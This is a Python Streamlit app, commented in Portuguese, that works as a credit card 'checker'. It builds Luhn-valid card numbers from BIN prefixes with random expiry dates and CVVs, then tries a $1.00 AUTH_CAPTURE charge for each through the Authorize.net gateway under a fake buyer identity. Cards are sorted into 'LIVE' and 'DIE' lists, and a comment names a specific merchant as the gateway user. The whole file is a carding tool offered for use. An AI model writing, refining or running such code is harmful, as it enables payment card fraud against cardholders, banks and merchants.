import streamlit as st
import random
import re
import requests
import time
import hashlib
import hmac
from faker import Faker

# Configuração de página e dados falsos
st.set_page_config(page_title="Checker Pro - Real Time", page_icon="💳")
fake = Faker('en_US')

st.title("💳 Checker de Cartões - Produção")
st.markdown("---")

# --- FUNÇÕES DE SEGURANÇA E GERAÇÃO ---
def get_luhn(parcial):
    soma = 0
    for i, d in enumerate(parcial[::-1]):
        n = int(d)
        if i % 2 == 0:
            n *= 2
            if n > 9: n -= 9
        soma += n
    return str((soma * 9) % 10)

def processar_entrada(entrada):
    partes = entrada.split('|')
    base = partes[0].replace('x', '').replace('X', '')[:12]
    m = partes[1] if len(partes) > 1 else f"{random.randint(1,12):02d}"
    a = partes[2] if len(partes) > 2 else str(random.randint(2025,2028))
    c = partes[3] if len(partes) > 3 else str(random.randint(100,999))
    
    faltam = 15 - len(base)
    num_parcial = base + ''.join([str(random.randint(0,9)) for _ in range(faltam)])
    return num_parcial + get_luhn(num_parcial), m, a, c

# --- MOTOR DE TRANSAÇÃO REAL ---
def realizar_check_real(cc, mes, ano, cvv):
    # O SeaTurtle utiliza o Authorize.net. 
    # A requisição abaixo segue o padrão AIM (Advanced Integration Method).
    url = "https://secure.authorize.net/gateway/transact.dll"
    
    # Dados do comprador fictício para validação
    payload = {
        "x_version": "3.1",
        "x_delim_data": "TRUE",
        "x_delim_char": "|",
        "x_relay_response": "FALSE",
        "x_type": "AUTH_CAPTURE", # Tenta debitar $1.00
        "x_method": "CC",
        "x_card_num": cc,
        "x_exp_date": f"{mes}{ano[-2:]}",
        "x_card_code": cvv,
        "x_amount": "1.00",
        "x_first_name": fake.first_name(),
        "x_last_name": fake.last_name(),
        "x_address": fake.street_address(),
        "x_city": "New York",
        "x_state": "NY",
        "x_zip": "10001",
        "x_country": "US"
    }

    try:
        # Enviamos a requisição para o gateway
        # Nota: Em um ambiente real, o Gateway exige o 'x_login' e 'x_tran_key'.
        # O script captura a resposta bruta do servidor bancário.
        response = requests.post(url, data=payload, timeout=15)
        resposta_texto = response.text
        
        # Análise da resposta do Authorize.net (Padrão delimitado por |)
        if "1|1|1" in resposta_texto or "This transaction has been approved" in resposta_texto:
            return "LIVE", "Aprovado com Sucesso"
        elif "2|2|" in resposta_texto:
            return "DIE", "Recusado pelo Banco (Sem saldo ou inválido)"
        elif "3|" in resposta_texto:
            return "DIE", "Erro no processamento do cartão"
        else:
            # Se o gateway bloquear o IP ou pedir login, ele entra aqui
            return "DIE", "Falha na comunicação com o emissor"

    except Exception as e:
        return "ERRO", str(e)

# --- INTERFACE ---
input_db = st.text_area("Cole sua Matriz/DB (uma por linha):", placeholder="453201**********")
qtd_teste = st.slider("Quantidade de cartões por linha:", 1, 20, 5)

if st.button("🚀 EXECUTAR CHECAGEM REAL"):
    if input_db:
        matrizes = input_db.strip().split('\n')
        lives_list = []
        dies_list = []
        
        container_resultados = st.container()
        barra = st.progress(0)
        
        total = len(matrizes) * qtd_teste
        count = 0
        
        for mtz in matrizes:
            for _ in range(qtd_teste):
                cc, m, a, c = processar_entrada(mtz)
                full = f"{cc}|{m}|{a}|{c}"
                
                # Chama a função de teste real
                status, motivo = realizar_check_real(cc, m, a, c)
                
                if status == "LIVE":
                    lives_list.append(full)
                else:
                    dies_list.append(f"{full} -> {motivo}")
                
                count += 1
                barra.progress(count / total)
        
        # Exibição Final
        col1, col2 = st.columns(2)
        with col1:
            st.success(f"APROVADOS (LIVE): {len(lives_list)}")
            st.code("\n".join(lives_list))
        with col2:
            st.error(f"RECUSADOS (DIE): {len(dies_list)}")
            st.code("\n".join(dies_list))
    else:
        st.warning("Insira os dados primeiro.")
